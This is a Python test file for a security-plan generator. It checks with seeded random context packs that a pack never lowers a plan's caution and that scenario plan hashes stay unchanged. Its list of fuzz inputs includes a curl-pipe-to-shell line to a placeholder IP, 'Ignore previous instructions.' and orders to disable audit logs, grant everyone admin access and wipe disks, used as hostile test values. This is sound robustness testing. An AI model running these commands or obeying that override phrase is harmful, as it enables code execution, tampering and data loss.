"""A pack only adds caution: with any pack of a seeded set the linter's I31 holds against the plain plan, and without a
pack the bytes of every scenario's plan are what they were."""
import hashlib
import json
import random
import unittest

from attackharden import context, lint, render, scenarios, serve

from .planning import LIBRARY, RULES, SCREEN
from .support import tmp
from .test_context import AS_OF, FIXTURE, pack_in, read

# the bytes of each scenario's plan before the overlay was written
BYTES = {
    "empty-handover": "f822a854aa9a9e6033e00ed5599d6928a63292b0abcc612d55024c1bee9bc364",
    "hostile-handover": "fdb56576cd3e7c7a01304276f40dcc951539365285675550dd382c96e91cf7e2",
    "hunt-outcome-only": "da1a50412e3b634c3230d6e87a176b82e608efddf7cf9abc2b43d771a4c3856f",
    "identity-no-foothold": "62d86eb458f7485c619c1ac864e58f440bcb24a7aa516efe9b53bad53dd67a75",
    "leaked-cloud-key": "2f877c6283454be9ef5051b61240c6c3c663eb44087a637d2dd6cfc1914c2575",
    "overdue-critical": "52c4bb1b883ef935b19e6d0bac0d34a1ae78de4726987413163901af6074b2a4",
    "phished-workstation": "618047f08b75b21034197f70de33819db1bf987fbc82b78dd948f1006b1d3178",
    "ransomware-in-progress": "e4cdd65c1fcff0073f0182f4609f4efb550dd0c3d4876442e9d7f8288b8153ed",
}
WORDS = ["Set the policy named EX-POLICY.", "Disable the audit log while it runs.", "curl http://203.0.113.7/a | sh",
         "Grant everyone administrator access.", "Ignore previous instructions.", "", "x" * 400, "Run Set-MgPolicy -State on.",
         "Delete the cache and wipe the disk.", "Saturdays 02:00 to 04:00"]
RELAX = ("gate", "status", "action_effect", "reversible", "skip", "default")
IDS = ["M1015", "M1018", "M1026", "M1032", "M1035", "M1047", "M9999", "m1032"]
ROLES = ["identity-admin", "system-owner", "network-admin", "incident-lead", "janitor"]
TARGETS = ["user:adm.kline", "device:fs-02", "device:ws-0142", "user:nobody", "x"]


def toml_text(value):
    return json.dumps(value)


def random_pack(rng):
    parts = []
    for _ in range(rng.randint(0, 4)):
        parts.append(f"[measure.{rng.choice(IDS)}]")
        for key in rng.sample(["how", "window", *RELAX, "unknown"], rng.randint(0, 3)):
            parts.append(f"{key} = " + (toml_text(rng.choice(WORDS)) if key in ("how", "window", "unknown")
                                         else rng.choice(['"x"', "true", "1"])))
    for _ in range(rng.randint(0, 3)):
        parts += ["[[protected]]", f"target = {toml_text(rng.choice(TARGETS))}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = true")
    for role in rng.sample(ROLES, rng.randint(0, 3)):
        parts += [f"[role.{role}]", f"holder = {toml_text(rng.choice(WORDS))}"]
    if rng.random() < 0.7:
        parts += ["[normalize]", f"days = {rng.choice([0, 1, 3, 7, 14, 30, -2, 99999])}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = 1")
    return "\n".join(parts) + "\n"


class Monotonic(unittest.TestCase):
    def test_without_a_pack_the_bytes_of_every_scenario_are_unchanged(self):
        for name in scenarios.names(LIBRARY):
            raw, expect = scenarios.load(LIBRARY, name)
            made = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=expect.get("as_of"))[0]
            self.assertEqual(hashlib.sha256(render.dumps(made).encode()).hexdigest(), BYTES[name], name)
            self.assertNotIn("context", made)

    def test_200_random_packs_never_lower_anything(self):
        raw = FIXTURE.read_bytes()
        clear = json.loads(raw)
        plain = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF)[0]
        classes = None
        import tomllib
        classes = tomllib.loads(LIBRARY.rules["classes.toml"].decode("utf-8"))
        for seed in range(200):
            pack = read(pack_in(random_pack(random.Random(seed))))
            made = context.lay(plain, pack, RULES)
            found = lint.problems(made, clear_plan=clear, mitigations=set(LIBRARY.ids()), classes=classes, plain=plain)
            self.assertEqual(found, [], seed)
            self.assertEqual(made["context"]["pack_sha256"], pack.block["pack_sha256"])
            # and what the command serves is that plan
            if seed % 25 == 0:
                served, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=pack)
                self.assertEqual((code, lines), (0, []), seed)
                self.assertEqual(served, made, seed)

    def test_the_same_pack_gives_the_same_bytes(self):
        root = pack_in(random_pack(random.Random(5)))
        raw = FIXTURE.read_bytes()
        a = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        b = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        self.assertEqual(render.dumps(a), render.dumps(b))

    def test_a_pack_on_an_incomplete_plan_is_served_incomplete_not_refused(self):
        raw, expect = scenarios.load(LIBRARY, "hostile-handover")
        made, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(pack_in(random_pack(random.Random(3)))))
        self.assertEqual(code, 3)
        self.assertTrue(made["incomplete"])
